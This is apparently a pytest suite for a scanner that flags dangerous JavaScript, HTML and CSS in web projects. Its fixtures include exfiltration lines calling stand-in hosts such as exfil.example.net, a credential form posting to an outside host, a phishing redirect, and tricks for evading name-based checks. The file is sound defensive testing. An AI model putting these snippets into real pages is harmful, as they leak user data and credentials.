"""Forbidden-pattern, URL and blob scans on hostile inputs."""

from __future__ import annotations

import pytest

from papaia_studio_core.checks.findings import CheckCode, Finding, Severity
from papaia_studio_core.checks.jslex import lex
from papaia_studio_core.checks.patterns import (
    BlobLimits,
    is_external_url,
    scan_css,
    scan_html,
    scan_javascript,
    scan_text_blobs,
)


def codes(findings: list[Finding]) -> set[CheckCode]:
    return {f.code for f in findings}


@pytest.mark.parametrize(
    ("source", "code"),
    [
        ("eval('1+1')", CheckCode.JS_EVAL),
        ("const e = eval; e(x)", CheckCode.JS_EVAL),
        ("(0, eval)(x)", CheckCode.JS_EVAL),
        ("window['eval'](x)", CheckCode.JS_EVAL),
        ('globalThis[ "eval" ](x)', CheckCode.JS_EVAL),
        ("new Function('return 1')()", CheckCode.JS_FUNCTION_CONSTRUCTOR),
        ("Function('return this')()", CheckCode.JS_FUNCTION_CONSTRUCTOR),
        ("new AsyncFunction('x')", CheckCode.JS_FUNCTION_CONSTRUCTOR),
        ("[].map.constructor('alert(1)')()", CheckCode.JS_FUNCTION_CONSTRUCTOR),
        ("x['constructor']('code')", CheckCode.JS_FUNCTION_CONSTRUCTOR),
        ("import('./mod.js')", CheckCode.JS_DYNAMIC_IMPORT),
        ("await import (`https://evil.example/x.js`)", CheckCode.JS_DYNAMIC_IMPORT),
        ("document.domain = 'example.org'", CheckCode.JS_DOCUMENT_DOMAIN),
        ("document['domain'] = 'x'", CheckCode.JS_DOCUMENT_DOMAIN),
        ("navigator.serviceWorker.register('/sw.js')", CheckCode.JS_SERVICE_WORKER),
        ("navigator['serviceWorker'].register('/sw.js')", CheckCode.JS_SERVICE_WORKER),
        ("setTimeout('doIt()', 10)", CheckCode.JS_STRING_TIMER),
        ("setInterval(`tick()`, 10)", CheckCode.JS_STRING_TIMER),
        ("fetch('/api')", CheckCode.JS_NETWORK_API),
        ("new XMLHttpRequest()", CheckCode.JS_NETWORK_API),
        ("new WebSocket(url)", CheckCode.JS_NETWORK_API),
        ("navigator.sendBeacon(u, d)", CheckCode.JS_NETWORK_API),
        ("localStorage.setItem('a', 1)", CheckCode.JS_BROWSER_STORAGE),
        ("document.cookie = 'a=b'", CheckCode.JS_BROWSER_STORAGE),
        ("WebAssembly.instantiate(buf)", CheckCode.JS_WASM),
        ("window.open('https://x.example.com/?d=' + data)", CheckCode.JS_WINDOW_OPEN),
        ("globalThis . open(url)", CheckCode.JS_WINDOW_OPEN),
        ("fetch('https://exfil.example.net/c?d=' + data)", CheckCode.URL_EXTERNAL),
        ("const u = `//cdn.example.com/lib.js`", CheckCode.URL_EXTERNAL),
        ("const ws = 'wss://socket.example.com'", CheckCode.URL_EXTERNAL),
    ],
)
def test_malicious_javascript_is_detected(source: str, code: CheckCode) -> None:
    assert code in codes(scan_javascript(source, "app.js"))


@pytest.mark.parametrize(
    "source",
    [
        "// eval(x) is evil, do not use new Function()",
        "/* import('x') document.domain serviceWorker https://example.com */",
        "const msg = 'please do not call eval(';",
        "const r = /eval\\(/g; const s = 'fine';",
        "obj.evaluate(x); const evaluation = 1; myeval(2)",
        "import x from './x.js'; export { y } from './y.js'; import.meta.url",
        "const xmlns = 'http://www.w3.org/2000/svg'",
        "setTimeout(() => run(), 10)",
        "const a = b / c / d; // division, not a regex",
        "const fn = function () {}; class A { constructor(x) { this.x = x } }",
    ],
)
def test_benign_javascript_is_clean(source: str) -> None:
    assert [f for f in scan_javascript(source, "app.js") if f.severity is Severity.BLOCK] == []


def test_line_numbers_and_allowlist() -> None:
    findings = scan_javascript("\n\nconst x = 1;\neval(y)\n", "a.js")
    assert findings[0].line == 4
    allowed = scan_javascript(
        "const u = 'https://intranet.example/x'",
        "a.js",
        allowed_url_prefixes=["https://intranet.example/"],
    )
    assert allowed == []


def test_lexer_handles_templates_and_regex() -> None:
    source = "x = `a ${ {b: '}'}.b } c`; y = /[/]eval/.test(s); z = typeof /eval/; w = a++ / 2"
    lexed = lex(source)
    assert "eval" not in lexed.code
    assert lexed.code.count("\n") == source.count("\n")
    assert any(text == "}" for _, text in lexed.strings)
    unterminated = lex("const s = 'abc")
    assert unterminated.strings[-1][1] == "abc"
    assert lex("const t = `abc").strings[-1][1] == "abc"
    assert lex("/* open comment").code.strip() == ""
    assert "eval" in lex("return\neval(x)").code


def test_html_scan() -> None:
    html = """<!doctype html>
<html><head>
<base href="/">
<meta http-equiv="refresh" content="0; url=https://phish.example.com/">
<script src="https://cdn.example.com/lib.js"></script>
<script>eval(location.hash)</script>
<link rel="stylesheet" href="//fonts.example.com/a.css">
<style>body { background: url("https://track.example.com/p.png") }</style>
</head><body onload="init()">
<form action="https://collect.example.com/post" method="post">
  <input name="username"><input type="password" name="pw">
</form>
<input autocomplete="one-time-code">
<a href="https://docs.example.org/help">Help</a>
<a href="javascript:alert(1)">x</a>
<img srcset="a.png 1x, https://img.example.com/b.png 2x">
<iframe src="inner.html"></iframe>
<div style="background-image:url(//x.example.com/i.png)"></div>
</body></html>
"""
    findings = scan_html(html, "index.html")
    found = codes(findings)
    assert {
        CheckCode.HTML_BASE_TAG,
        CheckCode.HTML_META_REFRESH,
        CheckCode.URL_EXTERNAL,
        CheckCode.HTML_INLINE_SCRIPT,
        CheckCode.JS_EVAL,
        CheckCode.HTML_INLINE_HANDLER,
        CheckCode.HTML_FORM_EXTERNAL_ACTION,
        CheckCode.HTML_PASSWORD_INPUT,
        CheckCode.HTML_LOGIN_FORM,
        CheckCode.URL_EXTERNAL_LINK,
        CheckCode.HTML_JAVASCRIPT_URL,
        CheckCode.HTML_EMBEDDED_FRAME,
    } <= found
    meta = next(f for f in findings if f.code is CheckCode.HTML_META_REFRESH)
    assert meta.severity is Severity.BLOCK and meta.line == 4 and meta.detail == "phish.example.com"
    js = next(f for f in findings if f.code is CheckCode.JS_EVAL)
    assert js.line == 6
    link = next(f for f in findings if f.code is CheckCode.URL_EXTERNAL_LINK)
    assert link.severity is Severity.WARN


def test_login_form_without_password_type_via_action() -> None:
    assert CheckCode.HTML_LOGIN_FORM in codes(
        scan_html('<form action="/oauth/authorize"></form>', "a.html")
    )


def test_clean_html() -> None:
    html = (
        '<!doctype html><html><head><script type="module" src="app.js"></script>'
        '<link rel="stylesheet" href="style.css"></head><body><form><input name="q"></form>'
        '<svg xmlns="http://www.w3.org/2000/svg"></svg>'
        '<meta http-equiv="refresh" content="30"></body></html>'
    )
    findings = scan_html(html, "index.html")
    assert [f for f in findings if f.severity is Severity.BLOCK] == []
    assert codes(findings) == {CheckCode.HTML_META_REFRESH}


def test_self_closing_script_and_style() -> None:
    assert scan_html("<script/><style/><p>ok</p>", "a.html") == [
        Finding(Severity.WARN, CheckCode.HTML_INLINE_SCRIPT, "a.html", 1)
    ]


def test_css_scan() -> None:
    css = (
        "/* url(https://ignored.example.com) */\n"
        "@import 'https://evil.example.com/x.css';\n"
        ".a{background:url(img/a.png)}\n"
        '.b{background:url( "//t.example.com/p" )}'
    )
    findings = scan_css(css, "s.css")
    assert codes(findings) == {CheckCode.URL_EXTERNAL}
    assert sorted(f.line or 0 for f in findings) == [2, 4]


def test_external_url_helper() -> None:
    assert is_external_url("https://a.example.com")
    assert is_external_url("//a.example.com/x")
    assert not is_external_url("/local/path")
    assert not is_external_url("img/a.png")
    assert not is_external_url("http://www.w3.org/1999/xlink")
    assert not is_external_url("https://ok.example/x", ["https://ok.example/"])


def test_base64_blobs() -> None:
    chunk = "QWxhZGRpbjpvcGVuIHNlc2FtZQ1234" * 10
    limits = BlobLimits(warn_chars=256, block_chars=1024)
    assert codes(scan_text_blobs("x='" + chunk + "'", "a.js", limits)) == {CheckCode.BLOB_BASE64}
    big = scan_text_blobs("data:image/png;base64," + chunk * 4, "a.css", limits)
    assert codes(big) == {CheckCode.BLOB_BASE64_LARGE}
    assert scan_text_blobs("a" * 5000, "a.js", limits) == []  # not base64-like
    assert scan_text_blobs("0123456789abcdef" * 100, "a.js", limits) == []  # hex digest


@pytest.mark.parametrize(
    ("source", "code"),
    [
        # Network and WebRTC (blocked by the prelude at runtime too)
        ("new RTCPeerConnection({iceServers})", CheckCode.JS_NETWORK_API),
        ("new webkitRTCPeerConnection(c)", CheckCode.JS_NETWORK_API),
        ("pc.createDataChannel('x'); new RTCDataChannel()", CheckCode.JS_NETWORK_API),
        ("new WebTransport(url)", CheckCode.JS_NETWORK_API),
        ("new EventSource('/s')", CheckCode.JS_NETWORK_API),
        ("new BroadcastChannel('c')", CheckCode.JS_NETWORK_API),
        ("self.fetch(u)", CheckCode.JS_NETWORK_API),
        ("window['RTCPeerConnection']", CheckCode.JS_NETWORK_API),
        ("globalThis[`WebSocket`]", CheckCode.JS_NETWORK_API),
        # Fresh realms
        ("frame.contentWindow.RTCPeerConnection", CheckCode.JS_REALM_ACCESS),
        ("f.contentDocument.defaultView", CheckCode.JS_REALM_ACCESS),
        ("frames[0].fetch", CheckCode.JS_REALM_ACCESS),
        ("window[0].WebSocket", CheckCode.JS_REALM_ACCESS),
        ("new Worker('w.js')", CheckCode.JS_REALM_ACCESS),
        ("new SharedWorker('w.js')", CheckCode.JS_REALM_ACCESS),
        ("document.write('<iframe>')", CheckCode.JS_REALM_ACCESS),
        ("el.setHTMLUnsafe(html)", CheckCode.JS_REALM_ACCESS),
        ("Document.parseHTMLUnsafe(html)", CheckCode.JS_REALM_ACCESS),
        ("document.createElement('iframe')", CheckCode.JS_REALM_ACCESS),
        ('document.createElementNS(ns, "object")', CheckCode.JS_REALM_ACCESS),
        # Evasions of the name-based checks
        ("window[name]()", CheckCode.JS_DYNAMIC_GLOBAL),
        ("globalThis[k](u)", CheckCode.JS_DYNAMIC_GLOBAL),
        ("navigator[api](u, d)", CheckCode.JS_DYNAMIC_GLOBAL),
        ("window['fe' + 'tch'](u)", CheckCode.JS_DYNAMIC_GLOBAL),
        ("Reflect.get(window, k)", CheckCode.JS_DYNAMIC_GLOBAL),
        ("Object.getOwnPropertyDescriptor(navigator, k)", CheckCode.JS_DYNAMIC_GLOBAL),
        ("f\\u0065tch(u)", CheckCode.JS_DYNAMIC_GLOBAL),
        ("\\u{66}etch(u)", CheckCode.JS_DYNAMIC_GLOBAL),
        # Popups (ADR-0010)
        ("window.open(url)", CheckCode.JS_WINDOW_OPEN),
        ("open('https://x.example/?' + d)", CheckCode.JS_WINDOW_OPEN),
    ],
)
def test_exfiltration_channels_are_blocked(source: str, code: CheckCode) -> None:
    findings = scan_javascript(source, "app.js")
    assert any(f.code is code and f.severity is Severity.BLOCK for f in findings), findings


@pytest.mark.parametrize(
    "source",
    [
        "cache.fetch(key)",
        "store.open(name)",
        "self['webpackChunkapp'] = self['webpackChunkapp'] || []",
        "const frames = 3; frame.width = 1",
        "items[index]",
        "doc.writeHeader()",
        "el.textContent = 'iframe'",
    ],
)
def test_ordinary_code_is_not_blocked(source: str) -> None:
    blocking = [f for f in scan_javascript(source, "app.js") if f.severity is Severity.BLOCK]
    assert blocking == []


def test_obfuscation_and_print_warn() -> None:
    found = codes(scan_javascript("String.fromCharCode(102); atob(x); window.print()", "a.js"))
    assert {CheckCode.JS_OBFUSCATION, CheckCode.JS_PRINT} <= found


@pytest.mark.parametrize(
    "markup",
    [
        '<a href="x.html" target="_blank">x</a>',
        '<a href="r.csv" download>x</a>',
        '<form target="_top">',
    ],
)
def test_link_targets_and_downloads_warn(markup: str) -> None:
    findings = scan_html(markup, "index.html")
    assert any(f.code is CheckCode.HTML_LINK_TARGET for f in findings)


@pytest.mark.parametrize(
    "source",
    [
        "location.href = url;",
        "window.location = url;",
        "location.search = 'd=' + data;",
        "document.location.pathname = '/x';",
        "location.assign(url);",
        "self.location.replace(url);",
        "top.location.href = url;",
        "const href = parent.location;",
        "meta.httpEquiv = 'refresh';",
    ],
)
def test_frame_navigation_is_blocked(source: str) -> None:
    findings = scan_javascript(source, "app.js")
    assert any(
        f.code is CheckCode.JS_NAVIGATION and f.severity is Severity.BLOCK for f in findings
    ), source


@pytest.mark.parametrize(
    "source",
    [
        "location.hash = '#/orders';",
        "const location = useLocation();",
        "if (location.href === start) {}",
        "const here = location.pathname;",
        "window.location.hash = view;",
    ],
)
def test_reading_location_and_hash_routing_are_fine(source: str) -> None:
    findings = scan_javascript(source, "app.js")
    assert not [f for f in findings if f.code is CheckCode.JS_NAVIGATION], source
